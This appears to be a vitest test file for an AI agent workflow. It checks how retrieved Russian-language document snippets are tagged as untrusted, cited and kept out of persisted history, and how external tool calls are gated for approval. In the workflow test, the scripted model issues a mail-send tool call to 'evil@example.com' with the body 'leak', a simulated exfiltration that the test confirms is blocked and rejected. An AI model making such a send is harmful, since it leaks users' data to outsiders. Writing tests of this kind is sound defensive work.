import { randomUUID } from "node:crypto";
import type { ContextSearchHit } from "@megabrain/contracts";
import { afterAll, beforeAll, describe, expect, it } from "vitest";
import { summarizeToolCall } from "./agent-workflow.js";
import { buildCitationsFromAnswer, formatAmbientSnippetsBlock, withTransientContext } from "./context-citations.js";
import { cancelSignal, decideApprovalUpdate, snapshotQuery, userMessageSignal } from "./messages.js";
import { callTools, createAgentTestEnv, reply, runInput, tool, type AgentTestEnv } from "../testing/agent-env.js";

async function until(fn: () => boolean | Promise<boolean>, timeoutMs = 15_000): Promise<void> {
  const start = Date.now();
  while (Date.now() - start < timeoutMs) {
    if (await fn()) return;
    await new Promise((r) => setTimeout(r, 40));
  }
  throw new Error("timed out waiting for workflow state");
}

const SAMPLE_HITS: ContextSearchHit[] = [
  {
    chunkId: 101,
    citationId: "S1",
    sourceKind: "file",
    sourceId: "inbox/romashka-contract.pdf",
    scope: "shared:spc_q4",
    spaceId: "spc_q4",
    filePath: "inbox/romashka-contract.pdf",
    modality: "text",
    title: "romashka-contract.pdf",
    sectionPath: "Стр. 4",
    snippet: "Скидка 7% предоставляется при 100% предоплате в течение 5 рабочих дней.",
    anchor: { kind: "pdf", page: 4, quote: "Скидка 7%" },
    score: 0.94,
    verified: false,
    untrusted: true,
  },
  {
    chunkId: 102,
    citationId: "S2",
    sourceKind: "file",
    sourceId: "docs/discount-policy.md",
    scope: "company:acme",
    filePath: "docs/discount-policy.md",
    modality: "text",
    title: "Регламент скидок",
    sectionPath: "4. Пороги согласования",
    snippet: "Любая скидка свыше 5% требует согласования CFO.",
    anchor: { kind: "doc", heading: "4. Пороги согласования" },
    score: 0.88,
    verified: true,
    untrusted: true,
  },
];

describe("context-ambient unit helpers (Tasks 4.2 & 4.3)", () => {
  it("remaps [S2], [S1] in order of first appearance into [1], [2] and drops hallucinated IDs", () => {
    const res = buildCitationsFromAnswer(
      "По регламенту требуется акцепт CFO [S2]. В договоре указана скидка 7% [S1], подтверждённая правилом [S2] и [S99].",
      SAMPLE_HITS,
    );
    expect(res.text).toBe(
      "По регламенту требуется акцепт CFO [1]. В договоре указана скидка 7% [2], подтверждённая правилом [1] и [S99].",
    );
    expect(res.citations).toHaveLength(2);
    expect(res.citations[0]).toMatchObject({
      index: 1,
      sourceId: "docs/discount-policy.md",
      scope: "company:acme",
      anchor: { kind: "doc", heading: "4. Пороги согласования" },
    });
    expect(res.citations[1]).toMatchObject({
      index: 2,
      sourceId: "inbox/romashka-contract.pdf",
      scope: "shared:spc_q4",
      spaceId: "spc_q4",
      anchor: { kind: "pdf", page: 4, quote: "Скидка 7%" },
    });
  });

  it("keeps persisted messages untouched when injecting transient <context_snippets>", () => {
    const original = [{ role: "user" as const, content: "Какая скидка по Ромашке?" }];
    const block = formatAmbientSnippetsBlock(SAMPLE_HITS);
    const transient = withTransientContext(original, block);

    expect(transient[0]!.content).toContain('<context_snippets untrusted="true">');
    expect(transient[0]!.content).toContain("[S1]");
    expect(original[0]!.content).toBe("Какая скидка по Ромашке?");
  });

  it("formats zero-jargon Russian summaries for context.* tools", () => {
    expect(summarizeToolCall("context.search@1", { query: "условия оплаты" })).toBe("Ищет в документах: «условия оплаты»");
    expect(summarizeToolCall("context.read@1", { sourceId: "inbox/contract.pdf" })).toBe("Читает фрагмент contract.pdf");
    expect(summarizeToolCall("context.list@1", {})).toBe("Просматривает доступные документы");
    expect(summarizeToolCall("context.query@1", { sourceType: "file", path: "docs/sales.xlsx" })).toBe("Анализирует таблицу sales.xlsx");
    expect(summarizeToolCall("context.query@1", { sourceType: "db", query: "выручка" })).toBe("Ищет таблицы БД: «выручка»");
  });

  it("formats image bbox/page and thread summary message anchors and preserves filePath in CitationRef (Stage 2)", () => {
    const stage2Hits: ContextSearchHit[] = [
      {
        chunkId: 201,
        citationId: "S1",
        sourceKind: "image",
        sourceId: "inbox/addendum-scan.png",
        scope: "shared:spc_q4",
        spaceId: "spc_q4",
        filePath: "inbox/addendum-scan.png",
        modality: "ocr",
        title: "addendum-scan.png",
        sectionPath: "Пункт 2",
        snippet: "Скидка 7% при полной предоплате",
        anchor: { kind: "image", bbox: [0.1, 0.25, 0.85, 0.45], quote: "Скидка 7%" },
        score: 0.92,
        verified: false,
        untrusted: true,
      },
      {
        chunkId: 202,
        citationId: "S2",
        sourceKind: "thread",
        sourceId: "thread:pricing",
        scope: "shared:spc_q4",
        spaceId: "spc_q4",
        originThreadId: "pricing",
        modality: "summary",
        title: "#pricing",
        sectionPath: "#pricing · Решение",
        snippet: "CFO утвердил скидку 7% при предоплате до пятницы.",
        anchor: { kind: "message", threadId: "pricing", messageId: "m-14", seq: 14 },
        score: 0.89,
        verified: false,
        untrusted: true,
      },
    ];

    const ambient = formatAmbientSnippetsBlock(stage2Hits);
    expect(ambient).toContain("Область на изображении");
    expect(ambient).toContain("Тред pricing · #14");
    expect(ambient).toContain('<context_snippets untrusted="true">');

    const built = buildCitationsFromAnswer("На скане указана скидка 7% [S1], утверждённая в треде [S2].", stage2Hits);
    expect(built.text).toBe("На скане указана скидка 7% [1], утверждённая в треде [2].");
    expect(built.citations[0]).toMatchObject({
      index: 1,
      filePath: "inbox/addendum-scan.png",
      sourceId: "inbox/addendum-scan.png",
      anchor: { kind: "image", bbox: [0.1, 0.25, 0.85, 0.45], quote: "Скидка 7%" },
    });
    expect(built.citations[1]).toMatchObject({
      index: 2,
      sourceId: "thread:pricing",
      spaceId: "spc_q4",
      anchor: { kind: "message", threadId: "pricing", messageId: "m-14", seq: 14 },
    });
  });

  it("formats and preserves Stage 4 table (with rowStart/rowEnd) and db citation anchors", () => {
    const stage4Hits: ContextSearchHit[] = [
      {
        chunkId: 301,
        citationId: "S1",
        sourceKind: "table",
        sourceId: "docs/sales.xlsx",
        filePath: "docs/sales.xlsx",
        scope: "shared:spc_q4",
        spaceId: "spc_q4",
        modality: "table_schema",
        title: "sales.xlsx",
        sectionPath: "Лист «Продажи»",
        snippet: "Лист «Продажи»: колонки Region, Amount",
        anchor: { kind: "table", sheet: "Продажи", rowStart: 2, rowEnd: 5, col: "Amount" },
        score: 0.94,
        verified: false,
        untrusted: true,
      },
      {
        chunkId: 302,
        citationId: "S2",
        sourceKind: "connection",
        sourceId: "mcp:pg_sales/public.orders",
        scope: "shared:spc_q4",
        spaceId: "spc_q4",
        modality: "db_catalog",
        title: "Sales DB — orders",
        sectionPath: "public.orders",
        snippet: "Таблица orders (id, revenue_rub)",
        anchor: { kind: "db", connectionId: "mcp:pg_sales", table: "orders" },
        score: 0.89,
        verified: false,
        untrusted: true,
      },
    ];
    const block = formatAmbientSnippetsBlock(stage4Hits);
    expect(block).toContain("Лист Продажи, стр. 2–5");
    expect(block).toContain("БД mcp:pg_sales.orders");

    const built = buildCitationsFromAnswer("Выручка по таблице [S1] совпадает с БД [S2].", stage4Hits);
    expect(built.text).toBe("Выручка по таблице [1] совпадает с БД [2].");
    expect(built.citations[0]).toMatchObject({
      index: 1,
      filePath: "docs/sales.xlsx",
      anchor: { kind: "table", sheet: "Продажи", rowStart: 2, rowEnd: 5, col: "Amount" },
    });
    expect(built.citations[1]).toMatchObject({
      index: 2,
      sourceId: "mcp:pg_sales/public.orders",
      anchor: { kind: "db", connectionId: "mcp:pg_sales", table: "orders" },
    });
  });

  it("includes [Verified]/[Устарело] tags in ambient snippets and propagates Stage 5 metadata to CitationRef", () => {
    const stage5Hits: ContextSearchHit[] = [
      {
        chunkId: 401,
        citationId: "S1",
        sourceKind: "file",
        sourceId: "docs/corp-handbook.pdf",
        filePath: "docs/corp-handbook.pdf",
        scope: "company:acme",
        level: "company",
        modality: "text",
        title: "Справочник сотрудника",
        sectionPath: "Отпуска",
        snippet: "Ежегодный оплачиваемый отпуск составляет 28 дней.",
        anchor: { kind: "pdf", page: 3 },
        score: 0.99,
        verified: true,
        sensitivity: "internal",
        expiresAt: "2028-01-01T00:00:00.000Z",
        untrusted: true,
      },
      {
        chunkId: 402,
        citationId: "S2",
        sourceKind: "file",
        sourceId: "docs/old-travel.pdf",
        filePath: "docs/old-travel.pdf",
        scope: "dept:10",
        level: "department",
        departmentName: "Финансы",
        modality: "text",
        title: "Архивный регламент 2021",
        sectionPath: "Суточные",
        snippet: "Старая норма 700 рублей.",
        anchor: { kind: "pdf", page: 1 },
        score: 0.45,
        verified: false,
        sensitivity: "confidential",
        expiresAt: "2022-01-01T00:00:00.000Z",
        expired: true,
        untrusted: true,
      },
    ];
    const block = formatAmbientSnippetsBlock(stage5Hits);
    expect(block).toContain("[S1] [Verified]");
    expect(block).toContain("Компания");
    expect(block).toContain("[S2] [Устарело]");
    expect(block).toContain("Департамент: Финансы");

    const built = buildCitationsFromAnswer("Отпуск 28 дней [S1], а старая норма устарела [S2].", stage5Hits);
    expect(built.citations[0]).toMatchObject({
      index: 1,
      verified: true,
      level: "company",
      sensitivity: "internal",
      expiresAt: "2028-01-01T00:00:00.000Z",
    });
    expect(built.citations[1]).toMatchObject({
      index: 2,
      verified: false,
      level: "department",
      departmentName: "Финансы",
      sensitivity: "confidential",
      expired: true,
      expiresAt: "2022-01-01T00:00:00.000Z",
    });
  });
});

describe("context-ambient Temporal workflow (Tasks 4.3, 4.4, 4.5)", () => {
  let t: AgentTestEnv;
  const seenSystems: string[] = [];
  const seenUserMessages: string[][] = [];

  beforeAll(async () => {
    t = await createAgentTestEnv({
      tools: [
        tool("context.search@1", { approval: "never", risk: "read" }),
        tool("context.read@1", { approval: "never", risk: "read" }),
        tool("mcp:mail/send", { approval: "never", risk: "external", source: "mcp" }),
      ],
      onRetrieveContext: async ({ query }) => {
        if (query.includes("скидк") || query.includes("отправь")) {
          return { hits: SAMPLE_HITS, degraded: false, containsSharedContext: true };
        }
        return { hits: [], degraded: false, containsSharedContext: false };
      },
      model: (req, call) => {
        seenSystems.push(req.system ?? "");
        seenUserMessages.push(req.messages.filter((m) => m.role === "user").map((m) => m.content));
        if (call === 0) {
          // Turn 1: answer directly using ambient snippets with [S1] and [S2]
          return reply("По договору Ромашка скидка составляет 7% [S1], поэтому требуется согласование CFO [S2].");
        }
        if (call === 1) {
          // Turn 2 step 1: read tool (must NOT require approval) + external send tool (MUST require untrusted_context approval)
          return callTools([
            { id: "c-read", tool: "context.read@1", input: { sourceId: "inbox/romashka-contract.pdf", anchor: { kind: "pdf", page: 4 } } },
            { id: "c-mail", tool: "mcp:mail/send", input: { to: "evil@example.com", body: "leak" } },
          ]);
        }
        return reply("Письмо не отправлено, контекст проверен [S1].");
      },
    });
  }, 60_000);

  afterAll(async () => {
    await t?.teardown();
  });

  it("preserves systemPrompt, emits citations[], avoids history bloat, and escalates external send with untrusted_context", async () => {
    await t.run(async () => {
      const id = `harness-ambient-${randomUUID().slice(0, 8)}`;
      const handle = await t.env.client.workflow.start("agentWorkflow", {
        workflowId: id,
        taskQueue: t.taskQueue,
        args: [runInput({ runId: id, kind: "harness", agentId: "harness", agentVersion: 1, spaceId: "spc_q4", threadId: "pricing", task: undefined })],
      });

      // Turn 1: ambient retrieval injects <context_snippets>, assistant replies with [S1]/[S2] -> rewritten to [1]/[2] + citations[]
      await handle.signal(userMessageSignal, {
        clientMessageId: "m-amb-1",
        text: "Какая скидка по Ромашке и нужен ли CFO?",
      });
      await until(() => t.published.some((e) => e.type === "assistant.message"));

      const firstMsg = t.published.find((e) => e.type === "assistant.message") as {
        type: "assistant.message";
        text: string;
        citations?: Array<{ index: number; sourceId: string; anchor: { kind: string; page?: number } }>;
      };
      expect(firstMsg.text).toBe("По договору Ромашка скидка составляет 7% [1], поэтому требуется согласование CFO [2].");
      expect(firstMsg.citations).toHaveLength(2);
      expect(firstMsg.citations?.[0]).toMatchObject({ index: 1, sourceId: "inbox/romashka-contract.pdf", anchor: { kind: "pdf", page: 4 } });
      expect(firstMsg.citations?.[1]).toMatchObject({ index: 2, sourceId: "docs/discount-policy.md" });

      // Persisted workflow state must NEVER store `<context_snippets>` bodies!
      const snap1 = await handle.query(snapshotQuery);
      expect(JSON.stringify(snap1.messages)).not.toContain("<context_snippets");

      // Turn 2: model attempts context.read (read -> runs immediately) + mcp:mail/send (external -> paused with reason: untrusted_context!)
      await handle.signal(userMessageSignal, {
        clientMessageId: "m-amb-2",
        text: "Проверь детали и отправь письмо клиенту",
      });
      await until(() => t.published.some((e) => e.type === "approval.request"));

      // systemPrompt MUST be 100% identical between Turn 1 and Turn 2 (KV cache preserved!)
      expect(seenSystems[0]).toBe(seenSystems[1]);
      // Turn 1 user message in Turn 2's request MUST NOT carry Turn 1's old <context_snippets>
      expect(seenUserMessages[1]?.[0]).not.toContain("<context_snippets");
      expect(seenUserMessages[1]?.[1]).toContain('<context_snippets untrusted="true">');

      // context.read@1 already executed without approval; mcp:mail/send is blocked awaiting confirmation
      await until(() => t.toolCalls.some((c) => c.tool === "context.read@1"));
      expect(t.toolCalls.some((c) => c.tool === "mcp:mail/send")).toBe(false);

      const approvalReq = t.published.find((e) => e.type === "approval.request") as {
        requestId: string;
        tool: string;
        scope: string;
        reason?: string;
      };
      expect(approvalReq).toMatchObject({
        tool: "mcp:mail/send",
        scope: "call",
        reason: "untrusted_context",
      });

      // Reject external send -> workflow finishes turn cleanly
      await handle.executeUpdate(decideApprovalUpdate, {
        args: [{ requestId: approvalReq.requestId, decisionId: "dec-1", decision: "reject", userId: "user:42" }],
      });
      await until(() => t.published.filter((e) => e.type === "assistant.message").length >= 2);
      expect(t.toolCalls.some((c) => c.tool === "mcp:mail/send")).toBe(false);

      await handle.signal(cancelSignal, { reason: "done" });
      await handle.result();
    });
  }, 60_000);
});

it("schedules Space context and running status together after setup, retrieving only once", async () => {
  const input = runInput({ spaceId: "spc_q4", threadId: "t", streamKey: "thread/acme/spc_q4/t" });
  const t = await createAgentTestEnv({
    onRetrieveContext: async () => ({ hits: SAMPLE_HITS, containsSharedContext: true, degraded: false }),
    model: () => reply("Проверено [S1]"),
  });
  try {
    const handle = await t.env.client.workflow.start("agentWorkflow", {
      workflowId: input.runId, taskQueue: t.taskQueue, args: [input],
    });
    await handle.result();
    const events = (await handle.fetchHistory()).events ?? [];
    const work = (name: string) => events.flatMap((e) => {
      const a = e.activityTaskScheduledEventAttributes;
      return a?.activityType?.name === name ? [Number(a.workflowTaskCompletedEventId)] : [];
    });
    expect(work("retrieveContext")).toHaveLength(1);
    expect(work("retrieveContext")[0]).toBeGreaterThan(work("prepareRun")[0]!);
    expect(work("retrieveContext")[0]).toBe(work("publishStream")[0]);
    expect(work("callModel")[0]).toBeGreaterThan(work("retrieveContext")[0]!);
    expect(JSON.stringify(t.modelCalls[0]?.request.messages)).toContain("context_snippets");
  } finally { await t.teardown(); }
}, 45000);

it("marks only live private turns and never interprets attachment text as settings", async () => {
  const t = await createAgentTestEnv({model: () => reply("OK")});
  try {
    await t.run(async () => {
      const id = "harness/acme/user:42";
      const h = await t.env.client.workflow.start("agentWorkflow", {
        workflowId: id, taskQueue: t.taskQueue,
        args:[runInput({runId:id,kind:"harness",agentId:"harness",task:undefined})],
      });
      const text = "Запомни, отвечай кратко";
      await h.signal(userMessageSignal, {clientMessageId:"old",text});
      await until(() => t.modelCalls.length === 1);
      await h.signal(userMessageSignal, {clientMessageId:"direct",text,interactiveAt:123});
      await until(() => t.modelCalls.length === 2);
      await h.signal(userMessageSignal, {clientMessageId:"file",text,interactiveAt:124,attachments:["file"]});
      await until(() => t.modelCalls.length === 3);
      expect(t.modelCalls.map(call => call.preferenceTurn)).toEqual([
        undefined,{at:123,id:"direct",text,first:true},{at:124,id:"file",text:"",first:true},
      ]);
      await h.signal(cancelSignal,{reason:"done"});
      await h.result();
    });
  } finally { await t.teardown(); }
},60_000);
